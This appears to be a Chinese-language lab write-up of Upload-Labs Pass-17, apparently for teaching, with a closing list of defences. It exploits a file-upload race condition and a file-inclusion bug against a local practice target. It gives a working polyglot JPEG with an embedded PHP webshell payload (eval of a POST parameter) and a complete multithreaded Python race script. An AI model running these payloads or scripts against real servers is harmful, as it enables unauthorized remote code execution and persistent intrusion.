---
layout: post
title: Upload‑Labs Pass‑17 条件竞争 抢unlink时间窗口getshell
date: 2026-12-02
categories: Upload-Labs
tags: [upload,文件上传,条件竞争,图片马,文件包含,BurpSuite]
---
## Upload‑Labs Pass‑17 条件竞争 抢unlink时间窗口getshell

## 题目描述
本关考点为**文件上传条件竞争漏洞**。业务逻辑发生改变：**先把文件保存到磁盘，再做图片校验，最后执行unlink删除原始文件**。
在文件写入磁盘到被删除之间存在极短时间窗口，我们需要抢这个时间窗口，配合`include.php`文件包含漏洞执行恶意PHP代码。
靶场地址：`http://127.0.0.1/upload-labs/Pass-17/index.php`

## 源码与校验逻辑分析
核心业务源码：
```php
$target_path = UPLOAD_PATH.'/'.basename($filename);   // ① 拼接保存路径，保留完整文件名
if (($fileext == "jpg") && ($filetype == "image/jpeg")) {
    if (move_uploaded_file($tmpname, $target_path)) {  // ② 文件落盘保存到upload目录
        $im = imagecreatefromjpeg($target_path);       // ③ GD库解析图片校验
        if ($im == false) {
            $msg = "该文件不是jpg格式的图片！";
            @unlink($target_path);                     // ④ 校验失败，删除文件
        } else {
            imagejpeg($im, $img_path);                 // ⑤ 图片二次渲染生成新文件
            @unlink($target_path);                     // ⑥ 删除原始上传文件
            $is_upload = true;
        }
    }
}
```

执行时序：
1. t0：`move_uploaded_file()`，文件写入磁盘 `upload/shell17.php.jpg`
2. t1：`imagecreatefromjpeg()`进行图片解析校验
3. t2：`unlink()`删除原始上传文件
> 
> 关键：**t0 ~ t2 这一小段时间内，文件真实存在于服务器磁盘上**。
> 文件名处理逻辑：`strrchr()`取最后一个`.`后面后缀做校验；`basename()`保留完整原始文件名保存。

`include.php` 文件包含漏洞源码：

```
$file = $_GET['file'];
if(isset($file)){
    include $file;
}
```

## 漏洞原理
条件竞争（Race Condition），属于业务时序逻辑漏洞。
1. 文件命名为 `shell17.php.jpg`：校验只取最后后缀`.jpg`，满足 jpg 校验条件；保存时完整文件名被保留。
2. 上传合法 JPEG 图片马，PHP 恶意代码写在图片末尾；文件先写入 upload 目录。
3. 服务器紧接着进行图片校验，无论校验成功失败，都会调用`unlink()`把原始文件删除。
4. 时间窗口极短，单线程很难命中，需要**多线程并发：一边循环上传，一边循环发起文件包含请求**。
5. `include()`不判断文件后缀，只要命中窗口，包含`.jpg`文件就会执行内部 PHP 代码。
6. 进阶持久化：利用窗口内执行的 PHP 调用`file_put_contents()`，在网站根目录写出全新 php 一句话，不再依赖转瞬即逝的竞争窗口。
> 
> 注意：00 截断在本关失效，PHP 会自动剔除 NUL 字符，无法绕过。

## 解题思路
1. 构造合法 jpg 图片马，文件名设置为`shell17.php.jpg`，payload 使用写文件代码，用于生成持久 webshell；
2. 使用多线程脚本，一部分线程循环上传图片马，另一部分线程循环请求 include.php 包含该文件；
3. 命中时间窗口后，payload 执行，在网站根目录生成`shell17plant.php`持久 shell；
4. 直接访问生成的 php 文件完成 getshell，不再需要竞争时间窗口。

## 解题步骤
### 生成图片马
使用 Pillow 生成 1×1 合法 jpg 图片，末尾追加写文件的 PHP payload。
> 
> payload 作用：一旦代码执行，就往网站根目录写出新 php 文件。

```
import io
from PIL import Image

# payload：执行后在网站根目录写入持久shell
php_payload = b"<?php file_put_contents('shell17plant.php', '<?php @eval($_POST[\"cmd\"]); ?>'); ?>"

buf = io.BytesIO()
#生成1*1白色JPG图片
Image.new("RGB", (1, 1), (255,255,255)).save(buf, format="JPEG")
img_data = buf.getvalue() + php_payload

# img_data 就是图片马二进制，后续脚本直接使用
```

### 多线程条件竞争脚本
> 
> 逻辑：2 个线程不停上传，8 个线程不停发起文件包含，持续跑 30 秒抢占时间窗口。
> `file_put_contents()`相对路径以`include.php`所在目录为基准，shell 生成在 upload‑labs 根目录。

```
import threading, time, requests
import io
from PIL import Image

BASE = "http://127.0.0.1/upload-labs/"
UPLOAD_URL  = BASE + "Pass-17/index.php"
INCLUDE_URL = BASE + "include.php?file=upload/shell17.php.jpg"
SHELL_URL   = BASE + "shell17plant.php"

#构造图片马二进制
php_payload = b"<?php file_put_contents('shell17plant.php', '<?php @eval($_POST[\"cmd\"]); ?>'); ?>"
buf = io.BytesIO()
Image.new("RGB", (1, 1), (255,255,255)).save(buf, format="JPEG")
img_bin = buf.getvalue() + php_payload

stop_event = threading.Event()

#上传线程函数
def upload_task():
    session = requests.Session()
    while not stop_event.is_set():
        session.post(
            UPLOAD_URL,
            files={"upload_file": ("shell17.php.jpg", img_bin, "image/jpeg")},
            data={"submit":"上传"},
            timeout=8
        )

#包含请求线程函数
def include_task():
    session = requests.Session()
    while not stop_event.is_set():
        try:
            session.get(INCLUDE_URL,timeout=3)
        except Exception:
            pass

#创建线程：2个上传，8个包含
threads = []
for _ in range(2):
    t = threading.Thread(target=upload_task)
    threads.append(t)
for _ in range(8):
    t = threading.Thread(target=include_task)
    threads.append(t)

#启动全部线程
for t in threads:
    t.daemon = True
    t.start()

#持续运行30秒
time.sleep(30)
stop_event.set()
time.sleep(1)

#检测持久shell是否生成成功
resp = requests.get(SHELL_URL,timeout=8)
if resp.status_code == 200:
    print("持久shell生成成功！地址：",SHELL_URL)
else:
    print("未命中竞争窗口，请重新运行脚本")
```

运行脚本，等待 30 秒。如果命中窗口，会在`upload‑labs`根目录生成`shell17plant.php`。

### 连接 webshell
打开蚁剑，填入地址：`http://127.0.0.1/upload-labs/shell17plant.php`，密码填写`cmd`，即可连接管理服务器。
> 
> 注意：
> 1. 时间窗口非常短，单线程几乎无法命中，必须并发多线程；
> 2. 直接访问`shell17.php.jpg`不会执行 PHP，必须经过`include.php`包含；
> 3. 测试结束后，手动删除生成的`shell17plant.php`残留文件。

## 踩坑指南
1. **时间窗口极短**，单线程 Burp 重复上传很难复现，必须多线程并发脚本。
2. 文件名必须为`shell17.php.jpg`，校验取最后一个后缀`.jpg`；00 截断本关无效。
3. jpg 图片直接浏览器访问不会解析 PHP，必须依靠`include.php`文件包含。
4. `file_put_contents()`使用相对路径，基准是`include.php`所在目录，shell 生成在 upload‑labs 根目录，不是 upload 文件夹。
5. 脚本如果多次跑不成功，可以适当调高线程数量或者延长 sleep 等待时间。
6. 测试完成记得手动清理生成的 webshell 残留文件。

## 知识点总结
1. **条件竞争（Race Condition）**：业务时序漏洞，先落盘文件，后校验删除，中间存在短暂可利用时间窗口。
2. `include()`函数不校验文件扩展名，包含 jpg 图片马依旧可以解析执行内部 PHP 代码。
3. 持久化利用思路：竞争窗口内执行写文件函数，生成永久 webshell，摆脱短暂时间窗口限制。
4. 防御方案：
   - 遵循**先校验，再落盘**的业务逻辑；
   - 上传文件存储到不可 web 访问的目录；
   - 上传文件强制随机重命名；
   - 上传目录禁止解析 PHP 脚本；
   - 禁止用户可控参数直接传入`include`、`require`等文件包含函数。
